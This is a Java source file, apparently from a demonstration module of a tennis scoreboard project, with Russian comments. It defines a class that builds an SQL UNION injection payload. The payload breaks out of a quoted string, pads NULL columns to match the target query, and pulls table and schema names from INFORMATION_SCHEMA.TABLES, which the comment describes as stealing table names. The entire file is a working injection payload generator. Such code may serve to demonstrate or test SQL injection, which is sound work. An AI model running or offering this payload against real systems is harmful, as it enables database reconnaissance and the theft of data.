package io.tennis_scoreboard.demo.payload;

/**
 * Формирует "полезную нагрузку" для `UNION`-инъекции, нацеленной на кражу имён таблиц.
 */
public class TableDiscoveryPayload extends UnionInjectionPayload {

    public TableDiscoveryPayload(int columnCount) {
        super(columnCount);
    }

    @Override
    public String get() {
        // Формируем плейсхолдеры для нужного числа колонок.
        // Данные извлекаем во 2-й и 3-й столбец.
        String unionSelect = "NULL, TABLE_NAME, TABLE_SCHEMA" + ", NULL".repeat(Math.max(0, columnCount - 3));
        return "dummy' UNION SELECT " + unionSelect + " FROM INFORMATION_SCHEMA.TABLES -- ";
    }
}
